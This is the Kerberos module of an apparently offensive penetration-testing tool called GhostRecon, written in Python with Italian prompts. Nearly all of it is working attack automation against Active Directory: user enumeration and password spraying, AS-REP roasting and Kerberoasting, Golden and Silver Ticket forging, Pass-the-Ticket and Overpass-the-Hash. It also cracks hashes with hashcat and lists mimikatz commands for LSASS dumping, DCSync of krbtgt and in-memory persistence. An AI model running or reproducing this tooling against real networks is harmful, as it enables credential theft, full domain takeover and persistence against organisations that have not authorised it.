# -*- coding: utf-8 -*-
"""
kerberos.py — GhostRecon
Kerberos attacks: kerbrute, AS-REP roasting, Kerberoasting, ticket attacks.
"""

import re
from pathlib import Path
from modules.output.ui import (
    section, info, ok, warn, err, found, tip, print_module_banner,
    print_menu, ask_choice, ask_string, ask_yes_no, pause,
    C, Y, G, R, M, W, BOLD, RST, DIM
)
from modules.output.utils import run, run_live, save_output, tool_ok, get_wordlist, now_ts


def menu_kerberos(session, jobs=None):
    target_ip = session.active_ip
    out_dir   = session.out_dir
    db        = session.db
    domain    = session.domain or ""

    print_module_banner(
        "KERBEROS ATTACKS",
        f"GhostRecon · target: {target_ip}",
        color=R
    )

    if not domain:
        domain = ask_string("Dominio AD (es. corp.local)")
        session.domain = domain

    opts = [
        ("kerbrute — User enum",        "Enum utenti validi via Kerberos pre-auth",  ""),
        ("kerbrute — Password spray",   "Spray password su lista utenti",             ""),
        ("AS-REP Roasting",             "GetNPUsers — utenti senza pre-auth",         ""),
        ("Kerberoasting",               "GetUserSPNs — hash TGS da SPN",              ""),
        ("Request TGT",                 "getTGT.py — richiedi ticket per utente",     "new"),
        ("Pass-the-Ticket",             "Usa ccache/kirbi per autenticazione",        "new"),
        ("Golden Ticket",               "Forge Golden Ticket (richiede krbtgt hash)", "new"),
        ("Silver Ticket",               "Forge Silver Ticket",                        "new"),
        ("Overpass-the-Hash",           "Converte NTLM hash in TGT Kerberos",         "new"),
        ("Crack Kerberos hashes",       "hashcat su hash AS-REP/TGS",                 ""),
        ("mimikatz hints",              "Tips comandi mimikatz per dump ticket",       "new"),
    ]

    while True:
        print_menu("KERBEROS", opts, back=True)
        choice = ask_choice("Selezione", len(opts))
        if choice == 0:
            break
        elif choice == 1:
            _kerbrute_user(target_ip, domain, out_dir, db, jobs)
        elif choice == 2:
            _kerbrute_spray(target_ip, domain, session, out_dir, db, jobs)
        elif choice == 3:
            _asrep_roast(target_ip, domain, session, out_dir, db)
        elif choice == 4:
            _kerberoast(target_ip, domain, session, out_dir, db)
        elif choice == 5:
            _get_tgt(target_ip, domain, session, out_dir, db)
        elif choice == 6:
            _pass_the_ticket(target_ip, domain, out_dir, db)
        elif choice == 7:
            _golden_ticket(target_ip, domain, session, out_dir, db)
        elif choice == 8:
            _silver_ticket(target_ip, domain, session, out_dir, db)
        elif choice == 9:
            _overpass_hash(target_ip, domain, session, out_dir, db)
        elif choice == 10:
            _crack_hashes(out_dir)
        elif choice == 11:
            _mimikatz_hints(target_ip, domain)
        pause()


# ── kerbrute ──────────────────────────────────────────────────────────────────

def _kerbrute_user(target_ip, domain, out_dir, db, jobs):
    section("kerbrute — User Enumeration")
    if not tool_ok("kerbrute"):
        warn("kerbrute non trovato. Installa: https://github.com/ropnop/kerbrute")
        tip("go install github.com/ropnop/kerbrute@latest")
        return

    wl = get_wordlist("users")
    if not wl:
        wl = ask_string("Path wordlist utenti")

    dc_ip = ask_string("DC IP", default=target_ip)
    out_file = out_dir / "kerbrute_users.txt"
    cmd = f"kerbrute userenum --dc {dc_ip} --domain {domain} {wl} -o {out_file} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")

    if jobs and ask_yes_no("Eseguire in background?", default=True):
        jobs.submit("kerbrute_enum", cmd, out_file, timeout=300)
        return

    output, _ = run_live(cmd, timeout=300)
    save_output(out_dir, "kerbrute_users_raw.txt", output)
    valid = re.findall(r"VALID USERNAME:\s*(\S+)", output)
    if valid:
        found(f"Utenti validi trovati: {len(valid)}")
        for u in valid:
            ok(f"  {M}{u}{RST}")
            if db:
                db.add_cred("kerberos", username=u.split("@")[0],
                             host_ip=target_ip, domain=domain)
    return valid


def _kerbrute_spray(target_ip, domain, session, out_dir, db, jobs):
    section("kerbrute — Password Spray")
    if not tool_ok("kerbrute"):
        warn("kerbrute non trovato.")
        return

    users_file = out_dir / "kerbrute_users.txt"
    if not users_file.exists():
        if session.usernames:
            users_file.write_text("\n".join(session.usernames))
        else:
            users_file = ask_string("Path file utenti")

    password = ask_string("Password da provare")
    dc_ip    = ask_string("DC IP", default=target_ip)
    out_file = out_dir / "kerbrute_spray.txt"
    cmd = f"kerbrute passwordspray --dc {dc_ip} --domain {domain} {users_file} '{password}' -o {out_file} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    warn("Password spray — attenzione al lockout!")

    if jobs and ask_yes_no("Eseguire in background?", default=False):
        jobs.submit("kerbrute_spray", cmd, out_file, timeout=300)
        return

    output, _ = run_live(cmd, timeout=300)
    valid = re.findall(r"VALID LOGIN:\s*(\S+):(\S+)", output)
    if valid:
        found(f"Login validi: {valid}")
        for u, p in valid:
            session.add_credential(u, password=p, service="kerberos", domain=domain)


# ── AS-REP Roasting ───────────────────────────────────────────────────────────

def _asrep_roast(target_ip, domain, session, out_dir, db):
    section("AS-REP Roasting — GetNPUsers")

    # Cerca targets nella sessione o chiedi
    targets_file = out_dir / "asrep_targets.txt"
    if not targets_file.exists():
        if session.usernames:
            targets_file.write_text("\n".join(session.usernames))
        else:
            targets_file = ask_string("Path file utenti target")

    out_hash = out_dir / "asrep_hashes.txt"

    # Prova con impacket
    tool = None
    for t in ("GetNPUsers.py", "impacket-GetNPUsers"):
        if tool_ok(t):
            tool = t
            break

    if not tool:
        warn("GetNPUsers non trovato. Installa: pip install impacket")
        return

    # Con o senza credenziali
    if session.usernames and session.passwords:
        u, p = session.usernames[0], session.passwords[0]
        cred = f"{domain}/{u}:{p}"
    else:
        cred = f"{domain}/"

    cmd = f"{tool} {cred}@{target_ip} -usersfile {targets_file} -format hashcat -outputfile {out_hash} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=120)

    if out_hash.exists() and out_hash.stat().st_size > 0:
        found("AS-REP hashes catturati!")
        print(out_hash.read_text())
        tip(f"Crack: hashcat -m 18200 {out_hash} /usr/share/wordlists/rockyou.txt")
        if db:
            db.add_loot("asrep_hash", "asrep_hashes.txt",
                        file_path=str(out_hash), host_ip=target_ip)
    else:
        info("Nessun hash AS-REP ottenuto.")
    save_output(out_dir, "asrep_raw.txt", output)


# ── Kerberoasting ─────────────────────────────────────────────────────────────

def _kerberoast(target_ip, domain, session, out_dir, db):
    section("Kerberoasting — GetUserSPNs")

    tool = None
    for t in ("GetUserSPNs.py", "impacket-GetUserSPNs"):
        if tool_ok(t):
            tool = t
            break
    if not tool:
        warn("GetUserSPNs non trovato. Installa: pip install impacket")
        return

    if session.usernames and session.passwords:
        u, p = session.usernames[0], session.passwords[0]
    else:
        u = ask_string("Username AD")
        p = ask_string("Password")

    out_hash = out_dir / "kerberoast_hashes.txt"
    cmd = (f"{tool} {domain}/{u}:{p}@{target_ip} "
           f"-request -format hashcat -outputfile {out_hash} 2>&1")
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=120)

    if out_hash.exists() and out_hash.stat().st_size > 0:
        found("Kerberoast hashes catturati!")
        count = out_hash.read_text().count("$krb5tgs$")
        ok(f"Hash TGS: {count}")
        tip(f"Crack: hashcat -m 13100 {out_hash} /usr/share/wordlists/rockyou.txt")
        if db:
            db.add_loot("kerberoast_hash", "kerberoast_hashes.txt",
                        file_path=str(out_hash), host_ip=target_ip)
    save_output(out_dir, "kerberoast_raw.txt", output)


# ── Ticket Operations ─────────────────────────────────────────────────────────

def _get_tgt(target_ip, domain, session, out_dir, db):
    section("getTGT.py — Request TGT")
    tool = "getTGT.py" if tool_ok("getTGT.py") else "impacket-getTGT"
    if not tool_ok(tool):
        warn("getTGT non trovato.")
        return
    if session.usernames and session.passwords:
        u, p = session.usernames[0], session.passwords[0]
    else:
        u = ask_string("Username")
        p = ask_string("Password")
    out_ccache = out_dir / f"{u}.ccache"
    cmd = f"{tool} {domain}/{u}:{p} -dc-ip {target_ip} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=30)
    save_output(out_dir, "tgt_raw.txt", output)

    # getTGT salva in cwd
    import shutil
    if Path(f"{u}.ccache").exists():
        shutil.move(f"{u}.ccache", out_ccache)
        found(f"TGT salvato: {out_ccache}")
        tip(f"export KRB5CCNAME={out_ccache}")
        tip(f"python3 psexec.py -k -no-pass {domain}/{u}@{target_ip}")
        if db:
            db.add_loot("ccache_tgt", f"{u}.ccache",
                        file_path=str(out_ccache), host_ip=target_ip)


def _pass_the_ticket(target_ip, domain, out_dir, db):
    section("Pass-the-Ticket")
    ccaches = list(out_dir.glob("*.ccache")) + list(out_dir.glob("loot/*.ccache"))
    if not ccaches:
        ccache = ask_string("Path file ccache ticket")
    else:
        info("Ticket disponibili:")
        for i, c in enumerate(ccaches, 1):
            ok(f"  {i}. {c.name}")
        c = ask_choice("Scegli ticket", len(ccaches), allow_zero=False)
        ccache = str(ccaches[c-1])

    print(f"\n  {B}Comandi per utilizzare il ticket:{RST}\n")
    commands = [
        f"export KRB5CCNAME={ccache}",
        f"python3 psexec.py -k -no-pass {domain}/@{target_ip}",
        f"python3 smbexec.py -k -no-pass {domain}/@{target_ip}",
        f"python3 wmiexec.py -k -no-pass {domain}/@{target_ip}",
        f"python3 secretsdump.py -k -no-pass {domain}/@{target_ip}",
    ]
    for c in commands:
        print(f"  {Y}>{RST} {c}")
    save_output(out_dir, "ptt_commands.txt", "\n".join(commands))


def _golden_ticket(target_ip, domain, session, out_dir, db):
    section("Golden Ticket — Forge TGT")
    warn("Richiede: krbtgt NTLM hash, Domain SID, Domain FQDN")
    tip("Ottieni krbtgt hash con: secretsdump.py / mimikatz lsadump::dcsync")

    domain_sid = ask_string("Domain SID (es. S-1-5-21-XXXXXXX)")
    krbtgt_hash = ask_string("krbtgt NTLM hash")
    target_user = ask_string("Username da impersonare", default="Administrator")

    tool = "ticketer.py" if tool_ok("ticketer.py") else "impacket-ticketer"
    if not tool_ok(tool):
        warn("ticketer.py non trovato.")
        return

    out_file = out_dir / f"golden_{target_user}.ccache"
    cmd = (f"{tool} -nthash {krbtgt_hash} -domain-sid {domain_sid} "
           f"-domain {domain} {target_user} 2>&1")
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=30)
    save_output(out_dir, "golden_ticket_raw.txt", output)

    if Path(f"{target_user}.ccache").exists():
        import shutil
        shutil.move(f"{target_user}.ccache", out_file)
        found(f"Golden Ticket salvato: {out_file}")
        tip(f"export KRB5CCNAME={out_file}")
        if db:
            db.add_loot("golden_ticket", f"golden_{target_user}.ccache",
                        file_path=str(out_file), host_ip=target_ip)


def _silver_ticket(target_ip, domain, session, out_dir, db):
    section("Silver Ticket — Forge TGS")
    warn("Richiede: service account NTLM hash, Domain SID, SPN")
    domain_sid   = ask_string("Domain SID")
    service_hash = ask_string("Service account NTLM hash")
    spn          = ask_string("SPN (es. cifs/server.domain.local)")
    target_user  = ask_string("Username impersonato", default="Administrator")
    service_name = spn.split("/")[0]

    tool = "ticketer.py" if tool_ok("ticketer.py") else "impacket-ticketer"
    if not tool_ok(tool):
        warn("ticketer.py non trovato.")
        return

    cmd = (f"{tool} -nthash {service_hash} -domain-sid {domain_sid} "
           f"-domain {domain} -spn {spn} {target_user} 2>&1")
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=30)
    save_output(out_dir, "silver_ticket_raw.txt", output)


def _overpass_hash(target_ip, domain, session, out_dir, db):
    section("Overpass-the-Hash")
    tip("Converti NTLM hash in TGT Kerberos — richiede getTGT.py")
    if session.hashes:
        u, h, ht = session.hashes[0]
    else:
        u = ask_string("Username")
        h = ask_string("NTLM hash (NT)")

    tool = "getTGT.py" if tool_ok("getTGT.py") else "impacket-getTGT"
    out_ccache = out_dir / f"{u}_opth.ccache"
    cmd = f"{tool} {domain}/{u} -hashes :{h} -dc-ip {target_ip} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=30)
    save_output(out_dir, "opth_raw.txt", output)
    import shutil
    if Path(f"{u}.ccache").exists():
        shutil.move(f"{u}.ccache", out_ccache)
        found(f"TGT da hash salvato: {out_ccache}")
        tip(f"export KRB5CCNAME={out_ccache}")


# ── Crack ─────────────────────────────────────────────────────────────────────

def _crack_hashes(out_dir):
    section("Crack Kerberos Hashes")
    hash_files = list(out_dir.glob("*hash*")) + list(out_dir.glob("*asrep*"))
    if not hash_files:
        hash_file = ask_string("Path file hash")
    else:
        info("Hash files disponibili:")
        for i, f in enumerate(hash_files, 1):
            ok(f"  {i}. {f.name}")
        c = ask_choice("Scegli file", len(hash_files), allow_zero=False)
        hash_file = str(hash_files[c-1])

    mode_opts = [
        ("AS-REP hashes", "-m 18200"),
        ("Kerberoast TGS", "-m 13100"),
    ]
    print_menu("Tipo hash", mode_opts, back=False)
    m = ask_choice("Tipo", 2, allow_zero=False)
    mode_flag = mode_opts[m-1][1]

    wl = get_wordlist("passwords") or ask_string("Path wordlist")
    rules = ask_yes_no("Usare regole hashcat (best64)?", default=True)
    rules_flag = "-r /usr/share/hashcat/rules/best64.rule" if rules else ""

    cmd = f"hashcat {mode_flag} {hash_file} {wl} {rules_flag} --force 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    tip("Questo può richiedere molto tempo — considera esecuzione in background")
    if ask_yes_no("Eseguire hashcat ora?", default=True):
        run_live(cmd, timeout=3600)


# ── Tips ──────────────────────────────────────────────────────────────────────

def _mimikatz_hints(target_ip, domain):
    section("mimikatz — Tips & Commands")
    print(f"\n  {B}Comandi mimikatz utili su host compromesso:{RST}\n")
    commands = [
        ("Privilege",         "privilege::debug"),
        ("Dump LSASS",        "sekurlsa::logonpasswords"),
        ("Dump NTLM hashes",  "lsadump::sam"),
        ("DCSync (DA req)",   f"lsadump::dcsync /domain:{domain} /user:krbtgt"),
        ("DCSync all users",  f"lsadump::dcsync /domain:{domain} /all /csv"),
        ("Export tickets",    "sekurlsa::tickets /export"),
        ("Golden ticket",     f"kerberos::golden /user:Administrator /domain:{domain} /sid:S-1-5-21-XXX /krbtgt:HASH /ptt"),
        ("Pass hash",         f"sekurlsa::pth /user:Administrator /domain:{domain} /ntlm:HASH /run:cmd.exe"),
        ("Patch LSASS",       "misc::memssp   (persistenza in LSASS)"),
    ]
    for name, cmd in commands:
        print(f"  {Y}▶{RST} {W}{name:<22}{RST} {DIM}{cmd}{RST}")
    print()
    tip("Alternativa: impacket secretsdump.py per dump remoto (no upload).")
